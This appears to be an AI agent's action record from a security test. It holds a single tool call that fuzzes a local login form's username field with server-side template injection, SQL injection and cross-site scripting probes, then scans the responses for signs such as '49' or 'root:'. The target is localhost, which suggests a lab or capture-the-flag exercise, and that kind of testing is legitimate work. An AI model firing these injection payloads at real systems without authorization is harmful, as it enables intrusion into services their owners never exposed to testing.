# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"启用 fuzztag 对 POST / username 发送 SSTI/SQLi 载荷","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"username":"{{params(payload)}}"},"fuzztag":true,"max-body-size":400,"max-requests":8,"method":"POST","redirect-times":0,"regexp":"49|Welcome|not found|root:","url":"http://127.0.0.1:32904/","variables":{"payload":["{{7*7}}","${7*7}","' OR 1=1--","test'","test\" OR \"\"=\"","\u003cscript\u003ealert(1)\u003c/script\u003e","{{7*'7'}}","{{config}}"]}},"identifier":"inject_login_username_v2"}
```

